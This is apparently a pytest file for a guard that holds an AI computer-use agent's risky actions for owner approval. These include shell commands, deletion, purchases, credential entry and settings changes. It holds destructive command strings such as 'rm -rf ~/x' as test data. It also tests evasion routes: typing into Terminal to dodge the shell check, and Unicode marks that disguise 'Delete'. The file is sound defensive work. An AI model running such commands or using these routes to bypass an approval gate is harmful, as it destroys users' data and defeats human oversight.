"""Tests for the deterministic live computer-use Guard (Task 3).

The Guard classifies a validated ``PlannedAction`` plus its resolved target (role, label,
app, URL, command) into a guard category, and keeps the session's owner decisions:
denied targets stay denied, "Allow for this task" covers the same category on the same
target only and is never offered for shell, purchase, credential or delete.
"""

from __future__ import annotations

import ast
import json
import sys
import unicodedata
from pathlib import Path
from typing import Any

import pytest

from agent_host.computer_use import guard as guard_module
from agent_host.computer_use.actions import PlannedAction, validate_action
from agent_host.computer_use.guard import Guard, GuardCategory, GuardVerdict
from agent_host.computer_use.screen_state import Element, ScreenState, parse_screen_state

REPO_ROOT = Path(__file__).resolve().parents[2]
FIXTURES = REPO_ROOT / "tests" / "fixtures" / "computer_use"
PROTOCOL_DOC = REPO_ROOT / "docs" / "computer-use-live-protocol.md"


# --- builders -------------------------------------------------------------------------


def el(
    id: int,
    role: str,
    label: str,
    frame: tuple[float, float, float, float] = (100.0, 100.0, 80.0, 24.0),
    *,
    subrole: str = "",
    focused: bool = False,
    secure: bool = False,
    value: str = "",
) -> Element:
    return Element(
        id=id,
        role=role,
        subrole=subrole,
        label=label,
        value=value,
        frame=frame,
        enabled=True,
        focused=focused,
        selected=False,
        secure=secure,
        text_selection=None,
        actions=("AXPress",),
    )


def screen(
    *elements: Element,
    app: str = "Safari",
    bundle: str = "com.apple.Safari",
    url: str = "",
    title: str = "Window",
    tier: str = "ax",
) -> ScreenState:
    return ScreenState(
        screenshot_png_b64="",
        width_pt=1440,
        height_pt=900,
        scale=2.0,
        app_name=app,
        bundle_id=bundle,
        window_title=title,
        url=url,
        elements=tuple(elements),
        truncated=False,
        tier=tier,
    )


def fixture_state(name: str) -> ScreenState:
    payload = json.loads((FIXTURES / name).read_text(encoding="utf-8"))
    return parse_screen_state(payload)


def plan(name: str, args: dict[str, Any], state: ScreenState) -> PlannedAction:
    return validate_action(name, {"intent": f"test {name}", **args}, state)


def verdict_for(name: str, args: dict[str, Any], state: ScreenState) -> GuardVerdict | None:
    return Guard().check(plan(name, args, state), state)


def category_of(name: str, args: dict[str, Any], state: ScreenState) -> GuardCategory | None:
    verdict = verdict_for(name, args, state)
    return verdict.category if verdict else None


WHY = {"why_coordinates": "no element covers that spot"}


# --- vocabulary -----------------------------------------------------------------------


def test_categories_match_the_protocol_vocabulary() -> None:
    assert [c.value for c in GuardCategory] == [c.name.lower() for c in GuardCategory]
    assert {c.value for c in GuardCategory} == {
        "delete",
        "send_submit",
        "purchase",
        "shell",
        "settings",
        "discard_unsaved",
        "permission",
        "credential",
        "unknown",
    }
    doc = PROTOCOL_DOC.read_text(encoding="utf-8")
    row = next(line for line in doc.splitlines() if line.startswith("| `guard.category`"))
    for category in GuardCategory:
        assert f"`{category.value}`" in row


# --- categories -----------------------------------------------------------------------


def test_search_box_enter_is_submit() -> None:
    state = screen(
        el(1, "AXWebArea", "Google", (0.0, 88.0, 1440.0, 812.0)),
        el(2, "AXTextField", "Search", (400.0, 300.0, 600.0, 40.0), subrole="AXSearchField",
           focused=True, value="cats"),
        url="https://www.google.com/",
        app="Google Chrome",
        bundle="com.google.Chrome",
    )
    verdict = verdict_for("key", {"combo": "return"}, state)
    assert verdict is not None
    assert verdict.category is GuardCategory.SEND_SUBMIT
    assert verdict.allow_for_task_permitted
    # I5: a key's target_key also names the combo.
    assert verdict.target_key == "send_submit|www.google.com|AXTextField|search|return"
    assert verdict.what and verdict.why
    assert verdict.frame == (400.0, 300.0, 600.0, 40.0)

    # Enter typed as part of the text submits too.
    assert category_of("type_text", {"element_id": 2, "text": "dogs\n"}, state) is (
        GuardCategory.SEND_SUBMIT
    )
    # Native search field, keypad enter, cmd+return.
    native = screen(el(3, "AXSearchField", "Search", focused=True), app="Mail",
                    bundle="com.apple.mail")
    assert category_of("key", {"combo": "enter"}, native) is GuardCategory.SEND_SUBMIT
    notes = screen(el(4, "AXTextArea", "Body", focused=True), app="Mail", bundle="com.apple.mail")
    assert category_of("key", {"combo": "cmd+return"}, notes) is GuardCategory.SEND_SUBMIT
    # A plain newline in a native multi-line text area is just a newline.
    assert category_of("key", {"combo": "return"}, notes) is None
    assert category_of("type_text", {"element_id": 4, "text": "line\nline"}, notes) is None
    # Enter with nothing focused: unknown receiver, err toward guarding.
    assert category_of("key", {"combo": "return"}, screen(el(5, "AXButton", "x"))) is (
        GuardCategory.SEND_SUBMIT
    )


def test_submit_buttons_on_the_signin_fixture() -> None:
    state = fixture_state("screen_state_chrome_truncated.json")
    verdict = verdict_for("click", {"element_id": 6}, state)  # "Next"
    assert verdict is not None
    assert verdict.category is GuardCategory.SEND_SUBMIT
    assert verdict.target_key == "send_submit|accounts.example.com|AXButton|next"
    assert '"Next"' in verdict.what
    for label in ("Submit", "Send", "Post", "Publish", "Search", "Go", "Log in", "Login",
                  "Sign in", "Signin", "Next", "Continue", "Save", "Apply", "Confirm",
                  "Reply all", "Tweet", "Sign up", "Register"):
        native = screen(el(9, "AXButton", label))
        assert category_of("click", {"element_id": 9}, native) is GuardCategory.SEND_SUBMIT, label
    # Word match, not substring.
    for label in ("Posts", "Gopher", "Saved items", "Nextcloud", "Logging"):
        assert category_of("click", {"element_id": 9}, screen(el(9, "AXButton", label))) is None


def test_typing_into_secure_field_is_credential_guard() -> None:
    state = fixture_state("screen_state_chrome_truncated.json")
    verdict = verdict_for("type_text", {"element_id": 3, "text": "hunter2"}, state)
    assert verdict is not None
    assert verdict.category is GuardCategory.CREDENTIAL
    assert not verdict.allow_for_task_permitted
    assert "hunter2" not in verdict.what and "hunter2" not in verdict.why
    assert "hunter2" not in verdict.target_key
    assert verdict.target_key == "credential|accounts.example.com|AXTextField|password"

    # Credential-looking labels count even when the field is not marked secure.
    for label in ("Password", "Passcode", "Card number", "CVV", "CVC", "SSN",
                  "Social Security number", "PIN", "Security code"):
        state = screen(el(9, "AXTextField", label))
        assert category_of("type_text", {"element_id": 9, "text": "1234"}, state) is (
            GuardCategory.CREDENTIAL
        ), label
    # The secure subrole alone is enough.
    sub = screen(el(9, "AXTextField", "Field", subrole="AXSecureTextField", secure=True))
    assert category_of("type_text", {"element_id": 9, "text": "x"}, sub) is (
        GuardCategory.CREDENTIAL
    )
    # Ordinary fields are not credentials.
    email = fixture_state("screen_state_chrome_truncated.json")
    assert category_of("type_text", {"element_id": 2, "text": "alex@example.com"}, email) is None


def test_typing_with_no_target_into_focused_secure_field_is_credential() -> None:
    state = screen(
        el(1, "AXTextField", "Email", (520.0, 300.0, 400.0, 48.0)),
        el(2, "AXTextField", "Account", (520.0, 372.0, 400.0, 48.0),
           subrole="AXSecureTextField", secure=True, focused=True),
        url="https://accounts.example.com/signin",
    )
    verdict = verdict_for("type_text", {"text": "hunter2"}, state)
    assert verdict is not None
    assert verdict.category is GuardCategory.CREDENTIAL
    assert not verdict.allow_for_task_permitted
    assert verdict.frame == (520.0, 372.0, 400.0, 48.0)

    # Focus on an ordinary field: not a credential.
    plain = screen(el(1, "AXTextField", "Email", focused=True))
    assert category_of("type_text", {"text": "alex@example.com"}, plain) is None


def test_typing_at_coordinates_over_secure_field_is_credential() -> None:
    state = screen(
        el(1, "AXWebArea", "Sign in", (0.0, 88.0, 1440.0, 812.0)),
        el(2, "AXGroup", "Form", (500.0, 280.0, 440.0, 200.0)),
        el(3, "AXTextField", "Account", (520.0, 372.0, 400.0, 48.0),
           subrole="AXSecureTextField", secure=True),
        url="https://accounts.example.com/signin",
    )
    # The smallest element containing the point is the secure field.
    verdict = verdict_for("type_text", {"x": 600, "y": 390, "text": "hunter2", **WHY}, state)
    assert verdict is not None
    assert verdict.category is GuardCategory.CREDENTIAL
    assert verdict.target_key == "credential|accounts.example.com|AXTextField|account"


def test_typing_with_undeterminable_target_is_credential() -> None:
    # No element under the point.
    state = screen(el(1, "AXTextField", "Email", (520.0, 300.0, 400.0, 48.0)))
    verdict = verdict_for("type_text", {"x": 50, "y": 800, "text": "x", **WHY}, state)
    assert verdict is not None
    assert verdict.category is GuardCategory.CREDENTIAL
    assert not verdict.allow_for_task_permitted
    # No target and nothing focused.
    assert category_of("type_text", {"text": "x"}, state) is GuardCategory.CREDENTIAL
    # Only a container under the point: the field that will get the text is unknown.
    web = screen(el(1, "AXWebArea", "Page", (0.0, 88.0, 1440.0, 812.0)), url="https://a.example/")
    assert category_of("type_text", {"x": 600, "y": 390, "text": "x", **WHY}, web) is (
        GuardCategory.CREDENTIAL
    )
    # Canvas tier: no element map at all.
    canvas = screen(tier="canvas")
    assert category_of("type_text", {"x": 600, "y": 390, "text": "x", **WHY}, canvas) is (
        GuardCategory.CREDENTIAL
    )
    # A text field under the point is determinable (and not a credential).
    assert category_of("type_text", {"x": 600, "y": 310, "text": "x", **WHY}, state) is None


def test_run_shell_never_task_allowable() -> None:
    state = screen()
    verdict = verdict_for("run_shell", {"command": "ls -la ~/Desktop"}, state)
    assert verdict is not None
    assert verdict.category is GuardCategory.SHELL
    assert not verdict.allow_for_task_permitted
    assert "ls -la ~/Desktop" in verdict.what  # the owner sees the exact command
    assert verdict.buttons == ("deny", "show_first", "once")

    guard = Guard()
    with pytest.raises(ValueError):
        guard.record(verdict, "task")
    guard.record(verdict, "once")
    assert not guard.is_preallowed(verdict)  # once never carries over
    assert not guard.is_denied(verdict)

    for category in (GuardCategory.SHELL, GuardCategory.PURCHASE, GuardCategory.CREDENTIAL,
                     GuardCategory.DELETE):
        assert not GuardVerdict.permits_task(category)
    for category in (GuardCategory.SEND_SUBMIT, GuardCategory.SETTINGS,
                     GuardCategory.DISCARD_UNSAVED, GuardCategory.PERMISSION):
        assert GuardVerdict.permits_task(category)


def test_enter_in_web_textarea_and_chat_apps_is_submit() -> None:
    # Web chat boxes are text areas that send on Enter.
    web = screen(el(1, "AXTextArea", "Message", focused=True), url="https://chat.example/c/1",
                 app="Google Chrome", bundle="com.google.Chrome")
    assert category_of("key", {"combo": "return"}, web) is GuardCategory.SEND_SUBMIT
    assert category_of("type_text", {"element_id": 1, "text": "hi\n"}, web) is (
        GuardCategory.SEND_SUBMIT
    )
    assert category_of("type_text", {"element_id": 1, "text": "hi"}, web) is None
    # Native chat apps send on Enter too.
    for bundle in ("com.tinyspeck.slackmacgap", "com.apple.MobileSMS", "com.hnc.Discord"):
        chat = screen(el(1, "AXTextArea", "Message", focused=True), app="Chat", bundle=bundle)
        assert category_of("key", {"combo": "return"}, chat) is GuardCategory.SEND_SUBMIT, bundle
        assert category_of("type_text", {"text": "hi\n"}, chat) is GuardCategory.SEND_SUBMIT
    # A native document text area is just a newline.
    notes = screen(el(1, "AXTextArea", "Body", focused=True), app="Notes",
                   bundle="com.apple.Notes")
    assert category_of("key", {"combo": "return"}, notes) is None
    assert category_of("type_text", {"text": "a\nb"}, notes) is None


def test_shell_in_a_terminal_app_is_shell() -> None:
    # Typing a command into Terminal and pressing Return must not dodge the run_shell guard.
    term = screen(el(1, "AXTextArea", "shell", focused=True), app="Terminal",
                  bundle="com.apple.Terminal")
    assert category_of("key", {"combo": "return"}, term) is GuardCategory.SHELL
    assert category_of("type_text", {"element_id": 1, "text": "rm -rf ~/x\n"}, term) is (
        GuardCategory.SHELL
    )
    assert category_of("type_text", {"element_id": 1, "text": "rm -rf ~/x"}, term) is None
    iterm = screen(el(1, "AXTextArea", "", focused=True), app="iTerm2",
                   bundle="com.googlecode.iterm2")
    assert category_of("key", {"combo": "enter"}, iterm) is GuardCategory.SHELL


def test_delete_discard_purchase_settings_permission() -> None:
    cases = {
        "Delete": GuardCategory.DELETE,
        "Remove from list": GuardCategory.DELETE,
        "Move to Trash": GuardCategory.DELETE,
        "Erase": GuardCategory.DELETE,
        "Uninstall": GuardCategory.DELETE,
        "Discard": GuardCategory.DISCARD_UNSAVED,
        "Don't Save": GuardCategory.DISCARD_UNSAVED,
        "Don’t Save": GuardCategory.DISCARD_UNSAVED,
        "Revert": GuardCategory.DISCARD_UNSAVED,
        "Buy now": GuardCategory.PURCHASE,
        "Pay": GuardCategory.PURCHASE,
        "Place your order": GuardCategory.PURCHASE,
        "Checkout": GuardCategory.PURCHASE,
        "Subscribe": GuardCategory.PURCHASE,
        "Allow": GuardCategory.PERMISSION,
        "Always Allow": GuardCategory.PERMISSION,
        "Grant access": GuardCategory.PERMISSION,
    }
    for label, expected in cases.items():
        state = screen(el(9, "AXButton", label))
        assert category_of("click", {"element_id": 9}, state) is expected, label
        assert category_of("double_click", {"element_id": 9}, state) is expected, label
    # Menu items count as well.
    menu = screen(el(9, "AXMenuItem", "Delete Note"), app="Notes", bundle="com.apple.Notes")
    assert category_of("click", {"element_id": 9}, menu) is GuardCategory.DELETE
    # The most restrictive category wins ("Save" is submit, "Don't Save" discards).
    both = screen(el(9, "AXButton", "Pay and send"))
    assert category_of("click", {"element_id": 9}, both) is GuardCategory.PURCHASE
    # cmd+delete trashes the selection in Finder.
    finder = screen(el(1, "AXList", "Files", focused=True), app="Finder", bundle="com.apple.finder")
    assert category_of("key", {"combo": "cmd+delete"}, finder) is GuardCategory.DELETE
    assert category_of("key", {"combo": "cmd+backspace"}, finder) is GuardCategory.DELETE
    # Dragging onto the Trash deletes.
    dock = screen(el(1, "AXCell", "Report.pdf", (100.0, 100.0, 60.0, 60.0)),
                  el(2, "AXDockItem", "Trash", (1300.0, 850.0, 50.0, 50.0)),
                  app="Finder", bundle="com.apple.finder")
    assert category_of("drag", {"element_id": 1, "to_element_id": 2}, dock) is (
        GuardCategory.DELETE
    )

    # Settings: any interaction in System Settings, and opening it.
    for bundle in ("com.apple.systempreferences", "com.apple.Settings"):
        settings = screen(el(90, "AXWindow", "Window", (0.0, 0.0, 1440.0, 900.0)), el(9, "AXCheckBox", "Wi-Fi"), app="System Settings", bundle=bundle)
        verdict = verdict_for("click", {"element_id": 9}, settings)
        assert verdict is not None and verdict.category is GuardCategory.SETTINGS, bundle
        assert verdict.allow_for_task_permitted
    for app in ("System Settings", "System Preferences", "system settings"):
        assert category_of("open_app", {"name": app}, screen()) is GuardCategory.SETTINGS, app


def test_destructive_dialog_button_errs_toward_delete() -> None:
    state = screen(
        el(1, "AXSheet", "", (500.0, 300.0, 400.0, 200.0)),
        el(2, "AXStaticText", "This item will be deleted immediately. You can't undo this.",
           (520.0, 320.0, 360.0, 40.0)),
        el(3, "AXButton", "OK", (800.0, 450.0, 80.0, 30.0)),
        el(4, "AXButton", "Cancel", (700.0, 450.0, 80.0, 30.0)),
        app="Finder",
        bundle="com.apple.finder",
    )
    assert category_of("click", {"element_id": 3}, state) is GuardCategory.DELETE
    assert category_of("click", {"element_id": 4}, state) is None  # backing out is safe
    # A dialog without destructive text does not turn "OK" into a delete (I6: "OK" is
    # now a submit word, so it is SEND_SUBMIT, which can be allowed for the task).
    calm = screen(
        el(1, "AXWindow", "Info", (500.0, 300.0, 400.0, 200.0), subrole="AXDialog"),
        el(2, "AXStaticText", "Export finished.", (520.0, 320.0, 360.0, 40.0)),
        el(3, "AXButton", "OK", (800.0, 450.0, 80.0, 30.0)),
    )
    assert category_of("click", {"element_id": 3}, calm) is GuardCategory.SEND_SUBMIT


def test_plain_navigation_click_is_not_guarded() -> None:
    textedit = fixture_state("screen_state_textedit.json")
    assert category_of("click", {"element_id": 9}, textedit) is None  # File menu
    assert category_of("click", {"element_id": 6}, textedit) is None  # Align Left
    assert category_of("click", {"element_id": 7}, textedit) is None  # the text area
    assert category_of("right_click", {"element_id": 8}, textedit) is None
    assert category_of("type_text", {"element_id": 7, "text": "Dentist 3pm"}, textedit) is None
    assert category_of("select_text", {"element_id": 7, "match": "Buy milk"}, textedit) is None
    assert category_of("scroll", {"element_id": 7, "direction": "down"}, textedit) is None
    assert category_of("key", {"combo": "cmd+b"}, textedit) is None
    # R52: leaving a non-browser app for a web host is SEND_SUBMIT; staying on the
    # browser's current host (no query, no userinfo) is plain navigation.
    assert category_of("navigate", {"url": "https://example.com/"}, textedit) is (
        GuardCategory.SEND_SUBMIT
    )
    page = screen(url="https://example.com/a", bundle="com.apple.Safari")
    assert category_of("navigate", {"url": "https://example.com/b"}, page) is None
    assert category_of("open_app", {"name": "Notes"}, textedit) is None
    assert category_of("focus_window", {"name": "Notes"}, textedit) is None
    assert category_of("wait", {"ms": 500}, textedit) is None
    assert category_of("ask_user", {"question": "Which one?"}, textedit) is None
    signin = fixture_state("screen_state_chrome_truncated.json")
    assert category_of("click", {"element_id": 5}, signin) is None  # "Forgot password?" link
    assert category_of("click", {"element_id": 3}, signin) is None  # focusing the field
    # Clicking into a search field focuses it; it does not submit.
    search = screen(el(9, "AXSearchField", "Search"))
    assert category_of("click", {"element_id": 9}, search) is None
    assert category_of("click", {"x": 10, "y": 10, **WHY}, search) is GuardCategory.UNKNOWN
    # Long non-command labels that merely mention a submit word ("post", "next") are
    # reading material, not a submit button.
    finder = screen(
        el(2, "AXLink", "Read the post about our next release", (10.0, 10.0, 300.0, 20.0)),
        el(3, "AXStaticText", "Sign in to see more", (10.0, 40.0, 200.0, 20.0)),
        el(4, "AXWebArea", "Weekly report - Example", (0.0, 88.0, 1440.0, 812.0)),
        app="Finder",
        bundle="com.apple.finder",
    )
    for element_id in (2, 3):
        assert category_of("click", {"element_id": element_id}, finder) is None, element_id
        assert category_of("double_click", {"element_id": element_id}, finder) is None
    # Short labels on links and generic clickable elements count for submit too.
    web = screen(
        el(1, "AXLink", "Place order", (10.0, 10.0, 100.0, 20.0)),
        el(2, "AXGroup", "Delete", (10.0, 40.0, 100.0, 20.0)),
        el(3, "AXLink", "Next", (10.0, 70.0, 100.0, 20.0)),
        url="https://shop.example/",
    )
    assert category_of("click", {"element_id": 1}, web) is GuardCategory.PURCHASE
    assert category_of("click", {"element_id": 2}, web) is GuardCategory.DELETE
    assert category_of("click", {"element_id": 3}, web) is GuardCategory.SEND_SUBMIT

    assert category_of("click", {"element_id": 4}, finder) is GuardCategory.UNKNOWN


def test_edge_rules() -> None:
    # Declining a permission is not a grant.
    for label in ("Don't Allow", "Don\u2019t Allow", "Not Now", "Deny"):
        assert category_of("click", {"element_id": 9}, screen(el(9, "AXButton", label))) is None
    # Keychain / password prompts: everything there is credential entry (allow once only).
    keychain = screen(el(9, "AXButton", "Always Allow"), app="SecurityAgent",
                      bundle="com.apple.SecurityAgent")
    verdict = verdict_for("click", {"element_id": 9}, keychain)
    assert verdict is not None and verdict.category is GuardCategory.CREDENTIAL
    assert not verdict.allow_for_task_permitted
    # Space activates the focused button.
    focused = screen(el(9, "AXButton", "Delete", focused=True))
    assert category_of("key", {"combo": "space"}, focused) is GuardCategory.DELETE
    # A coordinate click in System Settings is a settings change.
    settings = screen(app="System Settings", bundle="com.apple.systempreferences")
    verdict = verdict_for("click", {"x": 300, "y": 200, **WHY}, settings)
    assert verdict is not None and verdict.category is GuardCategory.SETTINGS
    assert verdict.what == "Click at (300, 200) in System Settings"
    assert verdict.frame == (300.0, 200.0, 0.0, 0.0)
    assert verdict.target_key == "settings|com.apple.systempreferences|point|300,200"
    # Untrusted labels are escaped onto one line, and shortening is marked.
    long = screen(el(9, "AXButton", "Delete\n" + "x" * 500))
    verdict = verdict_for("click", {"element_id": 9}, long)
    assert verdict is not None and "\n" not in verdict.what
    assert "Delete\\nxxx" in verdict.what
    assert "more chars)" in verdict.what and len(verdict.what) < 200
    assert ("x" * 500) in verdict.full_what
    # A malformed URL just loses its host scope.
    odd = screen(el(9, "AXButton", "Send"), url="http://[::1")
    verdict = verdict_for("click", {"element_id": 9}, odd)
    assert verdict is not None and verdict.target_key == "send_submit|com.apple.Safari|AXButton|send"


def terminal(*, bundle: str = "com.apple.Terminal", label: str = "shell") -> ScreenState:
    return screen(el(1, "AXTextArea", label, (0.0, 30.0, 800.0, 500.0), focused=True),
                  app="Terminal", bundle=bundle)


TERMINAL_BUNDLES = (
    "com.apple.Terminal",
    "com.googlecode.iterm2",
    "dev.warp.Warp-Stable",
    "com.mitchellh.ghostty",
    "org.alacritty",
    "net.kovidgoyal.kitty",
    "com.github.wez.wezterm",
)


def test_ctrl_m_and_ctrl_j_in_terminal_are_shell() -> None:
    # ctrl+m is carriage return and ctrl+j is line feed: both run the typed command.
    for bundle in TERMINAL_BUNDLES:
        for combo in ("ctrl+m", "ctrl+j", "control+m"):
            verdict = verdict_for("key", {"combo": combo}, terminal(bundle=bundle))
            assert verdict is not None, (bundle, combo)
            assert verdict.category is GuardCategory.SHELL, (bundle, combo)
            assert not verdict.allow_for_task_permitted


def test_any_nonnavigation_key_in_terminal_is_shell() -> None:
    state = terminal()
    for combo in ("return", "kp_enter", "ctrl+c", "ctrl+d", "ctrl+o", "cmd+v", "cmd+k",
                  "a", "f5", "cmd+shift+r", "option+return", "ctrl+r"):
        assert category_of("key", {"combo": combo}, state) is GuardCategory.SHELL, combo
    # Pure navigation keys are the only exceptions.
    for combo in ("up", "down", "left", "right", "pageup", "pagedown", "page_up", "home",
                  "end", "tab", "shift+tab", "escape", "esc", "cmd+c", "cmd+a"):
        assert category_of("key", {"combo": combo}, state) is None, combo
    # VS Code / Cursor: only when the focused element is the integrated terminal.
    for bundle in ("com.microsoft.VSCode", "com.todesktop.230313mzl4w4u92"):
        term = screen(el(1, "AXTextArea", "Terminal 1, zsh", focused=True), app="Code",
                      bundle=bundle)
        assert category_of("key", {"combo": "ctrl+m"}, term) is GuardCategory.SHELL, bundle
        assert category_of("key", {"combo": "cmd+v"}, term) is GuardCategory.SHELL, bundle
        editor = screen(el(1, "AXTextArea", "main.py", focused=True), app="Code",
                        bundle=bundle)
        assert category_of("key", {"combo": "cmd+v"}, editor) is None, bundle


def test_typed_newline_in_terminal_is_shell() -> None:
    state = terminal()
    for text in ("rm -rf ~/x\n", "ls\r", "a\r\nb", "sleep 1\x03", "x\x1b[A", "ls\t",
                 "ls\x85", "ls\u2028"):
        # Hand-built: Ruling 92 makes validation refuse most of these first; the guard
        # still classifies them (defense in depth).
        assert _typed_category({"element_id": 1, "text": text}, state) is (
            GuardCategory.SHELL
        ), repr(text)
        assert _typed_category({"text": text}, state) is GuardCategory.SHELL
    assert category_of("type_text", {"element_id": 1, "text": "rm -rf ~/x"}, state) is None
    code = screen(el(1, "AXTextArea", "Terminal 1, zsh", focused=True), app="Cursor",
                  bundle="com.todesktop.230313mzl4w4u92")
    assert category_of("type_text", {"text": "make\n"}, code) is GuardCategory.SHELL


def test_drag_to_trash_by_coordinates_is_delete() -> None:
    state = screen(
        el(1, "AXCell", "Report.pdf", (100.0, 100.0, 60.0, 60.0)),
        el(2, "AXDockItem", "Trash", (1300.0, 850.0, 50.0, 50.0)),
        el(3, "AXGroup", "Desktop", (0.0, 0.0, 1440.0, 900.0)),
        el(4, "AXCell", "Projects", (600.0, 380.0, 60.0, 60.0)),
        app="Finder",
        bundle="com.apple.finder",
    )
    verdict = verdict_for("drag", {"element_id": 1, "to_x": 1320, "to_y": 870, **WHY}, state)
    assert verdict is not None
    assert verdict.category is GuardCategory.DELETE
    assert not verdict.allow_for_task_permitted
    assert verdict.target_key == "delete|com.apple.finder|AXDockItem|trash"
    assert verdict.what == 'Drag "Report.pdf" onto "Trash" in Finder'
    for label in ("Bin", "Delete", "Move to Trash"):
        bin_state = screen(el(1, "AXCell", "a", (100.0, 100.0, 60.0, 60.0)),
                           el(2, "AXDockItem", label, (1300.0, 850.0, 50.0, 50.0)))
        assert category_of(
            "drag", {"element_id": 1, "to_x": 1320, "to_y": 870, **WHY}, bin_state
        ) is GuardCategory.DELETE, label
    # A drop onto an ordinary element (a folder) is not guarded.
    assert category_of("drag", {"element_id": 1, "to_x": 630, "to_y": 410, **WHY}, state) is None
    assert category_of("drag", {"element_id": 1, "to_element_id": 4}, state) is None


def test_drag_to_unresolvable_point_is_guarded() -> None:
    state = screen(el(1, "AXCell", "Report.pdf", (100.0, 100.0, 60.0, 60.0)),
                   app="Finder", bundle="com.apple.finder")
    verdict = verdict_for("drag", {"element_id": 1, "to_x": 1320, "to_y": 870, **WHY}, state)
    assert verdict is not None
    assert verdict.category is GuardCategory.DELETE  # fail closed: it may be the Trash
    assert not verdict.allow_for_task_permitted
    assert verdict.what == 'Drag "Report.pdf" onto the point (1320, 870) in Finder'
    assert verdict.target_key == "delete|com.apple.finder|point|1320,870"


def test_editor_with_unresolved_focus_fails_closed_to_shell() -> None:
    # Electron AX trees are often truncated: with nothing focused in VS Code / Cursor the
    # key may land in the integrated terminal, so it is SHELL (never task-allowable).
    for bundle in ("com.microsoft.VSCode", "com.todesktop.230313mzl4w4u92"):
        state = screen(el(1, "AXGroup", "Editor"), app="Code", bundle=bundle)
        for combo in ("ctrl+m", "return", "cmd+v"):
            verdict = verdict_for("key", {"combo": combo}, state)
            assert verdict is not None, (bundle, combo)
            assert verdict.category is GuardCategory.SHELL, (bundle, combo)
            assert not verdict.allow_for_task_permitted
        assert category_of("key", {"combo": "up"}, state) is None
    # "terminal" anywhere in the focused label counts.
    panel = screen(el(1, "AXTextArea", "Integrated terminal: zsh", focused=True), app="Code",
                   bundle="com.microsoft.VSCode")
    assert category_of("key", {"combo": "return"}, panel) is GuardCategory.SHELL


def test_only_text_entry_focus_is_exempt_from_word_rules() -> None:
    # Menu-bar items and containers are classified by their own label too (fail closed);
    # only clicking into a text field is exempt.
    state = screen(
        el(1, "AXMenuBarItem", "Go", (100.0, 0.0, 30.0, 24.0)),
        el(2, "AXWebArea", "Delete account - Example", (0.0, 88.0, 1440.0, 812.0)),
        el(3, "AXTextField", "Delete reason", (200.0, 300.0, 300.0, 30.0)),
        url="https://account.example/",
    )
    assert category_of("click", {"element_id": 1}, state) is GuardCategory.SEND_SUBMIT
    assert category_of("click", {"element_id": 2}, state) is GuardCategory.DELETE
    assert category_of("click", {"x": 900, "y": 600, **WHY}, state) is GuardCategory.DELETE
    assert category_of("click", {"element_id": 3}, state) is None
    # Page titles are not part of the enclosing walk: text on a page titled "Orders"
    # is not a purchase because of the title.
    page = screen(
        el(1, "AXWebArea", "Orders", (0.0, 88.0, 1440.0, 812.0)),
        el(2, "AXStaticText", "Welcome back", (100.0, 200.0, 200.0, 20.0)),
        url="https://shop.example/",
    )
    assert category_of("click", {"element_id": 2}, page) is None


def test_static_text_inside_delete_button_is_delete() -> None:
    state = screen(
        el(1, "AXButton", "Delete account", (500.0, 400.0, 200.0, 40.0)),
        el(2, "AXStaticText", "Delete account", (520.0, 410.0, 160.0, 20.0)),
        el(3, "AXButton", "", (800.0, 400.0, 40.0, 40.0)),
        el(4, "AXImage", "", (808.0, 408.0, 24.0, 24.0)),
        el(5, "AXGroup", "Remove", (900.0, 400.0, 100.0, 40.0)),
        el(6, "AXStaticText", "x", (910.0, 410.0, 20.0, 20.0)),
        url="https://account.example/settings",
    )
    verdict = verdict_for("click", {"element_id": 2}, state)
    assert verdict is not None and verdict.category is GuardCategory.DELETE
    # A coordinate click on the text resolves to the text, and is still DELETE.
    assert category_of("click", {"x": 600, "y": 420, **WHY}, state) is GuardCategory.DELETE
    # R26': static text outside a table/outline/list keeps the delete words.
    alone = screen(el(1, "AXStaticText", "Remove", (10.0, 10.0, 60.0, 20.0)))
    assert category_of("click", {"element_id": 1}, alone) is GuardCategory.DELETE
    # A text/image inside a generic clickable element inherits that element's label.
    assert category_of("click", {"element_id": 6}, state) is GuardCategory.DELETE
    # An unlabelled icon inside an unlabelled button stays unguarded.
    assert category_of("click", {"element_id": 4}, state) is None


def test_image_inside_buy_link_is_purchase() -> None:
    state = screen(
        el(1, "AXLink", "Buy now", (500.0, 400.0, 200.0, 200.0)),
        el(2, "AXImage", "Product photo", (510.0, 410.0, 180.0, 150.0)),
        url="https://shop.example/item",
    )
    verdict = verdict_for("click", {"element_id": 2}, state)
    assert verdict is not None and verdict.category is GuardCategory.PURCHASE
    assert not verdict.allow_for_task_permitted
    assert category_of("double_click", {"x": 600, "y": 480, **WHY}, state) is (
        GuardCategory.PURCHASE
    )


def test_long_label_with_delete_word_still_guarded() -> None:
    cases = {
        ("AXLink", "Delete this item from my saved list forever"): GuardCategory.DELETE,
        ("AXGroup", "Remove every photo from this shared album now"): GuardCategory.DELETE,
        ("AXLink", "Five ways to order better coffee online"): GuardCategory.PURCHASE,
        ("AXButton", "Erase all content and settings on this Mac"): GuardCategory.DELETE,
        ("AXImage", "Delete forever and never get it back"): GuardCategory.DELETE,
    }
    for (role, label), expected in cases.items():
        state = screen(el(9, role, label))
        assert category_of("click", {"element_id": 9}, state) is expected, (role, label)
    # The length relaxation only ever applies to submit words.
    long_submit = screen(el(9, "AXLink", "Continue reading the rest of this story"))
    assert category_of("click", {"element_id": 9}, long_submit) is None


def test_drag_onto_container_is_guarded() -> None:
    source = el(1, "AXCell", "Report.pdf", (100.0, 100.0, 60.0, 60.0))
    for role in ("AXWindow", "AXGroup", "AXScrollArea", "AXWebArea", "AXSplitGroup", "AXList"):
        state = screen(source, el(2, role, "Files", (0.0, 0.0, 1440.0, 900.0)),
                       app="Finder", bundle="com.apple.finder")
        by_point = verdict_for("drag", {"element_id": 1, "to_x": 1320, "to_y": 870, **WHY}, state)
        assert by_point is not None and by_point.category is GuardCategory.DELETE, role
        assert not by_point.allow_for_task_permitted
        by_id = verdict_for("drag", {"element_id": 1, "to_element_id": 2}, state)
        assert by_id is not None and by_id.category is GuardCategory.DELETE, role
    # A destination far larger than the dragged item is not a specific drop target.
    huge = screen(source, el(2, "AXTextArea", "Notes", (0.0, 0.0, 1400.0, 880.0)),
                  app="Finder", bundle="com.apple.finder")
    assert category_of("drag", {"element_id": 1, "to_element_id": 2}, huge) is (
        GuardCategory.DELETE
    )


def test_combining_marks_and_fillers_do_not_hide_delete() -> None:
    for label in (
        "De\u0301lete",  # combining acute
        "De\u0336lete",  # combining strikethrough
        "Del\u3164ete",  # Hangul filler
        "Del\u115fete",
        "Del\u1160ete",
        "Del\uffa0ete",
        "Del\u2800ete",  # braille blank
